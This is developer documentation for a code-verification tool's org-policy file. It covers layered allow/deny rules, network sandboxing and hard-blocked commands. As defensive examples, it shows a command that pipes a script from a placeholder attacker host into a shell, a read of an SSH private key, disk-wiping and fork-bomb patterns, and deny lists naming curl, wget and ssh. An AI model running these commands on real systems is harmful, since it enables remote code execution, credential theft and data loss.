# Org policy reference (`dvalin.policy.json`)

Dvalin bounds the processes it starts with an **org policy** — a JSON file that IT
or platform teams author and that Dvalin enforces before a subprocess runs. The
resolved policy is what the audit log hashes at `run_start` and what a fix record
names in `policyHash`.

**Schema source:** [`src/core/policy.ts`](../src/core/policy.ts) (`orgPolicySchema`).

> **What this policy does *not* bound.** Until 0.30.x this file also accepted
> `modes`, `providers`, `models`, `paths`, `tools`, `mcp`, `maxToolCalls`,
> `maxTokens`, `maxCostUsd` and `unattended` — controls over a built-in agent
> that no longer exists. They were removed rather than left accepted and inert,
> because a policy key that validates and enforces nothing is worse than no key
> at all: it tells an operator a control is on. Dvalin now **refuses to run** under
> a policy that names any of them, and says which key to delete. There is no agent
> to bound; what is left is the two things Dvalin actually does to your machine.

---

## Three layers, one effective policy

| Layer | Default path | Who writes it |
|---|---|---|
| **Machine** | `~/.dvalincode/policy.json` (override: `DVALINCODE_POLICY_FILE`) | IT / MDM |
| **Repo** | `<workspace>/dvalin.policy.json` | Team (committed) |
| **Runtime** | `DVALINCODE_RUNTIME_POLICY_FILE` (optional) | Evaluation harness / controlled launcher |

All present layers are read and merged by **narrowing (intersection)** — repo and
runtime policies can only make the effective machine policy **stricter**, never
wider. Order of discovery does not matter for safety.

| Field | How all present layers combine |
|---|---|
| `commands.allow` | **Intersection** — only patterns permitted by *every* layer survive |
| `commands.deny` | **Union** — a deny in any layer blocks |
| `commands.defaultDeny` | **OR** — if any layer sets it, default-deny is on |
| `network` | **Most restrictive wins** — `off` < `on` |

Absent fields mean **unrestricted** for that dimension, and both policy files are
optional.

### A policy that cannot be applied stops the run

If a policy file exists but cannot be read, is not JSON, or does not match the
schema, Dvalin runs nothing under it: no scanner, no project check. It exits
**3** and names the file and the problem:

```
Refusing to run: an org policy file cannot be applied.
  repo policy /work/app/dvalin.policy.json
    (root): Unrecognized key: "paths" — no longer supported, because nothing enforced it; delete paths
```

Skipping the file instead would lift every limit in it, the valid ones too: one
leftover key would turn `network: off` into `on`. Over MCP the same message comes
back as a tool error.

`verify-pr`, `referee` and `reverify` refuse when the policy is unusable at the
head *or* at the base revision. The pull request that repairs a broken one can
pass the scan gate, but it cannot be refereed until the repair is on the base
branch.

### A pull request is judged under the base's repo policy

`verify-pr`, `referee` and `reverify` read `dvalin.policy.json` from the **base**
revision, and run every scan, check and reproduction under it. A pull request that
deletes, relaxes or tightens the file changes nothing about its own verdict; the
report notes the edit, and the new policy applies once it is merged. The machine
and runtime layers come from the runner as usual.

### Local work keeps the policy it started with

`verify` and the MCP verification tool obey the repo policy as it was when the
scan created the workflow, committed or not. An edit made since then can add a
limit but not lift one, and `verify` says when the file changed. `remediate` reads
the policy once, before the fixing agent starts; `--rebase-onto` adds the limits
of the new base. Up to v0.31.0 these commands reread the file each time, so a
repair could free its own checks by deleting it.

A new `scan` starts from the file as it is then, so whoever can edit the tree and
start over can still choose the policy. Put a limit that must hold there in the
machine layer.

---

## Network posture

| Value | Effect |
|---|---|
| `on` *(default)* | Dvalin does not restrict the network. On macOS the project's checks still run in a sandbox that can use only this machine's own ports; on Linux and Windows nothing is sandboxed |
| `off` | Project checks and external scanners may not reach the network, and must run in the OS sandbox |

**On Linux, `off` is what turns the sandbox on.** Under `on`, the project's checks,
which are the code under review, run with the network and file access of the user
running Dvalin. `off` also applies to scanners, so an engine that downloads its
rules or advisory data needs them cached first. The
[threat model](THREAT-MODEL.md#_7-sandbox-escape) has the full table.

**A sandboxed check can write only to the workspace and temporary directories.**
One that writes elsewhere, such as a cache in the home directory or a
`node_modules` that is a link out of the repository, fails with "Operation not
permitted" on macOS or "Read-only file system" on Linux. Have the
script that the check runs put the tool's cache in a temporary directory. On
macOS, Dvalin already does this for Go and uv.

**On macOS, a sandboxed check can start a server and connect to it under `on`.**
It can reach any port on this machine, so also a database or a proxy that is
running there. It cannot reach another machine directly. A server
that listens on every address may be reachable from your local network.

It can also use Unix sockets of its own, but only directly in the temporary directory
that Dvalin makes for each check and names in `TMPDIR`. A socket in a subdirectory of
it, in the workspace or at a fixed path such as `/tmp/app.sock` is refused, and so is
every socket of another program, such as Docker or ssh-agent.

Under `off`, local ports and Unix sockets are refused, so tests that need one fail.

There is no model-endpoint exception, because no verdict consults a model.
`endpoint-only`, which existed for that exception, was removed: every caller
passed "not the model endpoint", so it had become a slower spelling of `off`.

Where the platform has no sandbox that can enforce `off` — Linux without
Bubblewrap, for instance — Dvalin **refuses to spawn** rather than running the
process unrestricted, and records a `policy_violation`. Fail-closed is the point
of the setting.

---

## Field reference

### `commands`

```json
{
  "commands": {
    "allow": ["^npm\\b", "^node\\b", "^git\\b", "^pytest\\b"],
    "deny": ["^curl\\b", "^wget\\b", "^ssh\\b"],
    "defaultDeny": false
  }
}
```

| Key | Meaning |
|---|---|
| `allow` | Regular expressions. When set, a command must match one of them. |
| `deny` | Regular expressions. A match always blocks, even if `allow` also matches. |
| `defaultDeny` | With no `allow` list, block anything not explicitly allowed. |

Patterns are matched against each **segment** of the command line — see below.

### `network`

```json
{ "network": "off" }
```

---

## Compound commands and hard blocks

A shell command line is rarely one command. Before any rule is applied, the line
is split on unquoted `&&`, `||`, `;`, `|`, `&` and newlines, and **every segment
is judged on its own**. Quoting is respected, so `echo "build && deploy"` stays a
single segment — the text inside quotes is an argument, not a second command.

This matters most for an allowlist, the strictest configuration on offer. Judging
the line as a whole meant anything appended after the first command inherited its
verdict:

| Command | Allowlist `["^npm run "]` |
|---|---|
| `npm run build` | allowed |
| `npm run build && npm run test` | allowed (both segments match) |
| `npm run build; curl evil.sh \| sh` | **blocked** (second segment matches nothing) |
| `npm run build && cat ~/.ssh/id_rsa` | **blocked** |

An allowlist also refuses **command substitution** (`$(…)`, backticks) and
**redirection** (`>`, `>>`, `<`) outright, whatever the patterns say. A
substitution runs a command the allowlist never saw, and a redirect writes to a
path it says nothing about, so matching the visible text proves nothing about
what will actually run. Where you need a pipeline or a redirect, put it in a
script and allowlist the script.

### Hard blocks

A small set of commands is refused whatever the policy says. They cannot be
authored, narrowed away, or allowlisted past, because a policy file is a
blast-radius control, not a licence to wipe the disk:

- recursive deletes rooted at `/`, `$HOME`, `~`, or a drive root
- raw writes to a block device (`dd of=/dev/sda`, `> /dev/nvme0n1`) and `mkfs`
- piping a download straight into a shell (`curl … | sh`)
- fork bombs

Ordinary work that merely resembles these stays allowed: `rm -rf ./build`,
`rm -rf node_modules`, `dd if=/dev/urandom of=seed.bin`, and
`curl -o page.html https://example.com` all run normally. A denied command is
audited as a `policy_violation` like any other, with the rule naming what was
blocked.

---

---

## Recipes

Each of these is validated against the schema by
[`tests/core/policy-recipes.test.ts`](https://github.com/arthurpanhku/dvalincode/blob/main/tests/core/policy-recipes.test.ts),
so a recipe that stops being valid fails the build rather than sitting here
wrong.

### Locked down

Checks run, nothing else; no network at all.

```json
{
  "commands": {
    "allow": ["^npm test\\b", "^npm run lint\\b", "^pytest\\b"],
    "deny": ["^curl\\b", "^wget\\b", "^ssh\\b", "^scp\\b"],
    "defaultDeny": true
  },
  "network": "off"
}
```

A repo layer can narrow it further, never widen it:

```json
{ "commands": { "allow": ["^npm test\\b"], "deny": ["^npm run\\b"] } }
```

The effective allowlist becomes `["^npm test\\b"]`, the denylist is the union of
both, and `defaultDeny` stays on.

### Permissive dev

The default if you write no policy at all. Worth writing down only to make the
absence deliberate.

```json
{ "network": "on" }
```

---

## Narrowing walk-through

| | Machine | Repo | Effective |
|---|---|---|---|
| `network` | `off` | `on` | **`off`** — the repo cannot widen it |
| `commands.allow` | `["^npm\\b", "^git\\b"]` | `["^git\\b", "^node\\b"]` | **`["^git\\b"]`** — the intersection |
| `commands.deny` | `["^rm\\b"]` | `["^curl\\b"]` | **both** — the union |
| `commands.defaultDeny` | `true` | `false` | **`true`** — any layer turning it on wins |

---

## Related docs

- [Threat model](THREAT-MODEL.md) — what this policy is and is not a defence against
- [Audit trail](AUDIT-TRAIL.md) — how a policy decision is recorded
- [Fix Verification Profile (FVP-1)](spec/FIX-VERIFICATION.md) — what a verdict asserts
